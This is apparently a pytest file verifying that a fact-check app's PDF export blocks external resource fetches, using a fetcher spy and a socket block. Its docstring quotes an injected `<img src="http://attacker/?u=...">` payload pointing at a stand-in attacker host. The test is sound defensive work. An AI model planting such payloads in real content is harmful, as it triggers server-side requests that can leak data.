"""PDF export never fetches an external resource — through the PRODUCTION call (P0.3).

Guards B5 (WeasyPrint 62.3 -> 70: ``default_url_fetcher`` is removed and a
plain-function fetcher raises, so every export breaks unless the fetcher is
rewritten). F-SEC-05: poisoned claim text such as
``<img src="http://attacker/?u=...">`` must not make the server call out.

The render runs through ``checks._build_check_pdf_bytes`` itself — the same
``weasyprint.HTML(string=..., url_fetcher=_block_pdf_network_fetch).write_pdf()``
line production uses — with only the DB reads and the template stubbed. The
template carries one external ``<img>`` and one ``data:`` PNG.

Absence of an error proves nothing: WeasyPrint swallows fetcher exceptions and
just leaves the image out. So two independent observations are asserted:
  * a spy wrapped round the real fetcher sees the external URL and refuses it;
  * a socket block records any attempt to resolve or connect off-host — none.

Under ``CI=true`` a missing native library (Pango/GLib) FAILS this test rather
than skipping it: a silent skip would let B5 ship an export that cannot render.
"""

import base64
import io
import os
import socket
from types import SimpleNamespace

import pytest
from jinja2 import DictLoader, Environment, select_autoescape
from PIL import Image

from app.api.v1 import checks

EXTERNAL = "https://example.com/x.png"
_LOOPBACK = {"127.0.0.1", "::1", "localhost"}


def _weasyprint_or_skip():
    try:
        import weasyprint  # noqa: F401  (loads the native libraries)
    except (ImportError, OSError) as exc:
        if os.environ.get("CI", "").lower() == "true":
            pytest.fail(f"WeasyPrint unusable in CI (native libs missing?): {exc}")
        pytest.skip(f"WeasyPrint native libs unavailable locally: {exc}")


def _data_png() -> str:
    buf = io.BytesIO()
    Image.new("RGB", (4, 4), (0, 128, 0)).save(buf, format="PNG")
    return "data:image/png;base64," + base64.b64encode(buf.getvalue()).decode()


TEMPLATE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>P0 export</title></head>
<body>
  <h1>Report {{ check.id }}</h1>
  <p>Poisoned claim text with an external image:</p>
  <img src="{{ external }}" alt="external">
  <p>Inline image:</p>
  <img src="{{ data_png }}" alt="inline">
</body></html>"""


class _EmptySession:
    """The export reads claims, then evidence per claim: zero claims here."""

    async def execute(self, _stmt):
        return SimpleNamespace(scalars=lambda: SimpleNamespace(all=lambda: []))


@pytest.fixture
def socket_block(monkeypatch):
    """Record (and refuse) every off-host resolve/connect during the render."""
    attempts = []
    real_connect = socket.socket.connect
    real_getaddrinfo = socket.getaddrinfo

    def _host(address):
        return address[0] if isinstance(address, tuple) else address

    def connect(sock, address):
        if _host(address) in _LOOPBACK:  # asyncio's own self-pipe on Windows
            return real_connect(sock, address)
        attempts.append(("connect", address))
        raise OSError("network blocked by test")

    def getaddrinfo(host, *args, **kwargs):
        if host in _LOOPBACK or host is None:
            return real_getaddrinfo(host, *args, **kwargs)
        attempts.append(("getaddrinfo", host))
        raise OSError("network blocked by test")

    monkeypatch.setattr(socket.socket, "connect", connect)
    monkeypatch.setattr(socket, "getaddrinfo", getaddrinfo)
    return attempts


@pytest.fixture
def fetch_spy(monkeypatch):
    """Wrap the REAL fetcher; the export looks it up by module global."""
    seen = []
    real = checks._block_pdf_network_fetch

    def spy(url, *args, **kwargs):
        try:
            result = real(url, *args, **kwargs)
        except Exception as exc:
            seen.append((url, "refused", type(exc).__name__))
            raise
        seen.append((url, "served", None))
        return result

    monkeypatch.setattr(checks, "_block_pdf_network_fetch", spy)
    return seen


@pytest.fixture
def stub_export_inputs(monkeypatch):
    from app.services import report_revisions

    env = Environment(
        loader=DictLoader({"pdf/fact_check_report.html": TEMPLATE}),
        autoescape=select_autoescape(["html", "xml"]),
    )
    env.globals.update(external=EXTERNAL, data_png=_data_png())
    monkeypatch.setattr(checks, "jinja_env", env)
    monkeypatch.setattr(report_revisions, "snapshot_from_rows", lambda c, r: {})

    async def _identify(session, snapshot):
        return {"revisionId": None, "contentHash": "x", "status": "unretained"}

    monkeypatch.setattr(report_revisions, "identify_snapshot", _identify)


async def test_external_image_is_never_fetched_and_pdf_renders(
    stub_export_inputs, fetch_spy, socket_block
):
    """B5: production fetcher refuses the external <img>; data: is served."""
    _weasyprint_or_skip()

    pdf = await checks._build_check_pdf_bytes(
        SimpleNamespace(id="chk_p0_export"), _EmptySession()
    )

    assert pdf[:5] == b"%PDF-"
    assert len(pdf) > 1000

    # The fetcher WeasyPrint consulted is the production one, and it refused.
    # (Which exception type refuses it is the fetcher's business: B5 may change it.)
    assert [(u, o) for u, o, _ in fetch_spy if u == EXTERNAL] == [(EXTERNAL, "refused")]
    assert [u for u, outcome, _ in fetch_spy if outcome == "served"] == [
        u for u, _, _ in fetch_spy if u.startswith("data:")
    ]
    assert any(u.startswith("data:image/png") for u, o, _ in fetch_spy if o == "served")

    # And nothing tried to reach the network by any other route.
    assert socket_block == []


def test_production_fetcher_refuses_external_directly(socket_block):
    """B5: the fetcher itself raises for an external URL without touching the
    network (WeasyPrint relies on the raise to drop the resource)."""
    with pytest.raises(ValueError):
        checks._block_pdf_network_fetch(EXTERNAL)
    assert socket_block == []
